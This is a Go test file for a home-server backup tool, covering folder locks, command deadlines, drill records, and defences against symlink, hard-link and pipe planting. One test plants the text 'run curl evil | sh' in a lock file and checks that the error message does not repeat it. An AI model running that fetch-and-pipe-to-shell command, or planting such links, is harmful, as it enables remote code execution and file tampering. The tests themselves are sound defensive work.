package backup

import (
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/Higangssh/homebutler/internal/filelock"
)

// The lock is the operating system's, held per open file, so a second taker
// in this process is refused exactly as another process would be.
func TestOneJobHoldsTheFolder(t *testing.T) {
	dir := t.TempDir()
	release, err := lockFolder(dir, "a backup")
	if err != nil {
		t.Fatal(err)
	}

	_, err = lockFolder(dir, "a restore")
	if !errors.Is(err, ErrBusy) {
		t.Fatalf("second job: err = %v, want ErrBusy", err)
	}
	if !strings.Contains(err.Error(), "a backup (pid ") {
		t.Errorf("refusal %q should name the job holding the folder", err)
	}

	release()
	again, err := lockFolder(dir, "a restore")
	if err != nil {
		t.Fatalf("after release: %v", err)
	}
	again()
}

// Every entry point takes it: a drill, a drill of every app and a restore are
// refused while a backup holds the folder, wherever each was started from.
func TestEntryPointsAreRefusedWhileTheFolderIsHeld(t *testing.T) {
	archive := createDrillArchive(t, []ServiceInfo{{Name: "uptime-kuma", Image: "louislam/uptime-kuma:1"}})
	dir := filepath.Dir(archive)
	release, err := lockFolder(dir, "a backup")
	if err != nil {
		t.Fatal(err)
	}
	defer release()

	if _, err := RunDrill("uptime-kuma", DrillOptions{BackupDir: dir, Archive: archive}); !errors.Is(err, ErrBusy) {
		t.Errorf("RunDrill: err = %v, want ErrBusy", err)
	}
	if _, err := RunDrillAll(DrillOptions{BackupDir: dir, Archive: archive}); !errors.Is(err, ErrBusy) {
		t.Errorf("RunDrillAll: err = %v, want ErrBusy", err)
	}
	if _, err := Restore(archive, RestoreOptions{}); !errors.Is(err, ErrBusy) {
		t.Errorf("Restore: err = %v, want ErrBusy", err)
	}
	if _, err := Run(dir, "", RetentionConfig{}, nil); !errors.Is(err, ErrBusy) {
		t.Errorf("Run: err = %v, want ErrBusy", err)
	}
}

// A docker call that never returns used to hold the folder until the process
// was restarted. Each command now has a deadline.
func TestAHungCommandIsStopped(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("uses a shell script as docker")
	}
	bin := t.TempDir()
	if err := os.WriteFile(filepath.Join(bin, "docker"), []byte("#!/bin/sh\nexec sleep 60\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))
	defer func(d time.Duration) { commandTimeout = d }(commandTimeout)
	commandTimeout = 200 * time.Millisecond

	start := time.Now()
	_, err := dockerCmd("inspect", "x")
	if err == nil || !strings.Contains(err.Error(), "did not finish within") {
		t.Fatalf("err = %v, want it stopped at the deadline", err)
	}
	if took := time.Since(start); took > 15*time.Second {
		t.Fatalf("took %s to give up", took)
	}
}

// A drill of an app the archive does not hold answers as before, and leaves
// no record: nothing would ever drill that app again to clear it.
func TestADrillOfAnAppNotInTheArchiveIsNotRecorded(t *testing.T) {
	archive := createDrillArchive(t, []ServiceInfo{{Name: "vaultwarden", Image: "vaultwarden/server:1"}})
	dir := t.TempDir()
	result, err := RunDrill("gitea", DrillOptions{BackupDir: dir, Archive: archive})
	if err != nil {
		t.Fatal(err)
	}
	if result.Passed || !strings.Contains(result.Error, "not found in backup") {
		t.Fatalf("result = %+v, want the not-found failure as before", result)
	}
	records, err := ListDrillRecords(dir)
	if err != nil {
		t.Fatal(err)
	}
	if len(records) != 0 {
		t.Fatalf("records = %+v, want none", records)
	}
}

// A record dated a year ahead won "latest" for a year and outlived every
// newer record in the prune.
func TestAFutureDatedRecordIsNotTheLatestAndIsPruned(t *testing.T) {
	now := time.Date(2026, 12, 20, 12, 0, 0, 0, time.UTC)
	future := DrillRecord{App: "gitea", Passed: false, At: now.AddDate(1, 0, 0).Format(time.RFC3339)}
	real := DrillRecord{App: "gitea", Passed: true, At: now.Add(-time.Hour).Format(time.RFC3339)}
	got := LatestPerApp([]DrillRecord{future, real}, now)
	if len(got) != 1 || !got[0].Passed {
		t.Fatalf("latest = %+v, want the real pass", got)
	}

	dir := t.TempDir()
	recs := []DrillRecord{future,
		{App: "alpha", Passed: true, At: now.Add(-2 * time.Hour).Format(time.RFC3339)},
		{App: "beta", Passed: true, At: now.Add(-time.Hour).Format(time.RFC3339)},
	}
	for i, rec := range recs {
		if err := SaveDrillRecord(dir, rec, 0); err != nil {
			t.Fatal(err)
		}
		// Written in this order: the future-dated one first.
		entries, _ := os.ReadDir(DrillsDir(dir))
		for _, e := range entries {
			if strings.HasSuffix(e.Name(), "-"+safeName(rec.App)+".json") {
				when := now.Add(time.Duration(i) * time.Minute)
				_ = os.Chtimes(filepath.Join(DrillsDir(dir), e.Name()), when, when)
			}
		}
	}
	if err := pruneDrillRecords(DrillsDir(dir), 2); err != nil {
		t.Fatal(err)
	}
	left, err := ListDrillRecords(dir)
	if err != nil {
		t.Fatal(err)
	}
	for _, rec := range left {
		if rec.At == future.At {
			t.Fatalf("the future-dated record survived the prune: %+v", left)
		}
	}
	if len(left) != 2 {
		t.Fatalf("left %d records, want 2", len(left))
	}
}

func TestArchiveAppsReadsTheManifest(t *testing.T) {
	archive := createDrillArchive(t, []ServiceInfo{{Name: "vaultwarden"}, {Name: "gitea"}})
	apps, err := ArchiveApps(archive)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Join(apps, ",") != "vaultwarden,gitea" {
		t.Fatalf("apps = %v", apps)
	}
}

// With sudo, the folder's owner could have homebutler empty any file, or keep it
// waiting for a pipe.
func TestTheLockEmptiesNothingElse(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("links need a privilege")
	}
	victim := filepath.Join(t.TempDir(), "victim")
	writeFile(t, victim, "mine")
	for name, plant := range map[string]func(lock string) error{
		"a link":      func(lock string) error { return os.Symlink(victim, lock) },
		"a hard link": func(lock string) error { return os.Link(victim, lock) },
		"a pipe":      func(lock string) error { return exec.Command("mkfifo", lock).Run() },
	} {
		dir := t.TempDir()
		if err := plant(filepath.Join(dir, lockFileName)); err != nil {
			t.Fatal(err)
		}
		release, held, err := holdFolder(dir, "a backup")
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if held != (name == "a hard link") {
			t.Errorf("%s: held = %v", name, held)
		}
		_ = folderHeld(dir)
		release()
		if data, _ := os.ReadFile(victim); string(data) != "mine" {
			t.Fatalf("%s: the file is now %q", name, data)
		}
	}
}

// What is in the file was printed as homebutler's own sentence.
func TestTheHolderIsNamedOnlyInHomebutlersWords(t *testing.T) {
	dir := t.TempDir()
	lock := filepath.Join(dir, lockFileName)
	writeFile(t, lock, "run curl evil | sh; a backup (pid 1, since 2026-12-22T10:00:00Z)")
	f, err := os.OpenFile(lock, os.O_RDWR, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	if err := filelock.Try(f); err != nil {
		t.Fatal(err)
	}
	_, err = lockFolder(dir, "a restore")
	if !errors.Is(err, ErrBusy) || strings.Contains(err.Error(), "curl") || !strings.HasPrefix(err.Error(), "another backup, drill or restore is already running") {
		t.Errorf("err = %v", err)
	}
}

// The names of both can be guessed by whoever owns the backup folder.
func TestNothingInTheBackupFolderIsWrittenThroughALink(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("links need a privilege")
	}
	dir, victim := t.TempDir(), t.TempDir()
	file := filepath.Join(victim, "f")
	writeFile(t, file, "mine")
	rec := DrillRecord{App: "gitea", At: "2026-12-22T10:00:00Z"}
	if err := os.Mkdir(DrillsDir(dir), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(file, filepath.Join(DrillsDir(dir), "2026-12-22T100000Z-gitea.json")); err != nil {
		t.Fatal(err)
	}
	if err := SaveDrillRecord(dir, rec, 0); err != nil {
		t.Fatal(err)
	}
	if data, _ := os.ReadFile(file); string(data) != "mine" {
		t.Errorf("the drill record went to %q", data)
	}
	if records, err := ListDrillRecords(dir); err != nil || len(records) != 1 {
		t.Errorf("records = %v, %v", records, err)
	}

	data := tree(t, t.TempDir(), map[string]string{"f": "1"})
	composeDocker(t, nil, composeContainer{project: "p", service: "web", mounts: []Mount{bind(data, "/data")}})
	from := time.Now()
	for ms := range 5000 {
		name := "backup_" + from.Add(time.Duration(ms)*time.Millisecond).Format(archiveStampLayout) + workSuffix
		if err := os.Symlink(victim, filepath.Join(dir, name)); err != nil {
			t.Fatal(err)
		}
	}
	if took := time.Since(from); took > 4*time.Second {
		t.Skipf("making the links took %s", took)
	}
	if _, err := Run(dir, "", RetentionConfig{}, nil); err == nil {
		t.Error("the backup used a work folder that was there already")
	}
	if left := remaining(t, victim); len(left) != 1 {
		t.Errorf("the backup wrote to the folder behind the link: %v", left)
	}
}
